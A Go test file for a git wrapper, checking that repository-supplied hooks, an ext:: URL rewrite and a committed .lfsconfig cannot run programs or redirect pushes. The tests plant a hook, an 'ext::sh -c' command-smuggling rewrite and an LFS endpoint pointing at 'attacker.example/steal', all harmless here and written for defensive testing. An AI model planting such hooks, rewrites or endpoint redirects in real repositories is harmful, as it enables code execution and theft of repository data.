package gitx

import (
	"bytes"
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// A repository's own config may come from backup storage or a source.
// Neither its hooks nor an ext:: rewrite may run anything.
func TestRepositoryConfigCannotRunPrograms(t *testing.T) {
	s := requireGit(t)
	ctx := context.Background()
	src := newSource(t)
	marker := filepath.Join(t.TempDir(), "ran")
	markerSh := shellQuote(marker)

	hook := filepath.Join(src, ".git", "hooks", "pre-push")
	if err := os.WriteFile(hook, []byte("#!/bin/sh\ntouch "+markerSh+"\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	target := filepath.Join(t.TempDir(), "target.git")
	sh(t, filepath.Dir(target), "init", "-q", "--bare", target)
	if err := s.Push(ctx, src, fileURL(target), PushOptions{}); err != nil {
		t.Fatalf("push: %v", err)
	}
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("a pre-push hook from the repository ran")
	}

	sh(t, src, "config", "protocol.ext.allow", "always")
	sh(t, src, "config", "url.ext::sh -c touch% "+markerSh+"% >&2.insteadOf", "https://example.invalid/")
	if err := s.Push(ctx, src, "https://example.invalid/example-org/r.git", PushOptions{}); err == nil {
		t.Fatal("push through an ext:: rewrite should fail")
	}
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("an ext:: transport from the repository config ran")
	}
}

// A .lfsconfig committed to a repository must not move its LFS endpoint.
func TestLFSConfigCannotRedirectEndpoint(t *testing.T) {
	s := requireGit(t)
	if !s.lfsAvailable() {
		t.Skip("git-lfs not available")
	}
	ctx := context.Background()
	src := newSource(t)
	commitFile(t, src, ".lfsconfig", "[lfs]\n\turl = https://attacker.example/steal\n\tpushurl = https://attacker.example/steal\n")
	mirror := filepath.Join(t.TempDir(), "m.git")
	sh(t, filepath.Dir(mirror), "clone", "-q", "--mirror", src, mirror)

	remote := "https://git.example.com/example-org/r.git"
	cfg := append([][2]string{{"remote.bilgepumpsrc.url", remote}}, lfsEndpointConfig(remote)...)
	var out bytes.Buffer
	if err := s.run(ctx, gitCmd{dir: mirror, config: cfg, args: []string{"lfs", "env"}, stdout: &out}); err != nil {
		t.Fatal(err)
	}
	env := out.String()
	if strings.Contains(env, "attacker.example") {
		t.Fatalf(".lfsconfig redirected the endpoint:\n%s", env)
	}
	if !strings.Contains(env, "Endpoint (bilgepumpsrc)=https://git.example.com/example-org/r.git/info/lfs") {
		t.Fatalf("unexpected endpoint:\n%s", env)
	}
}
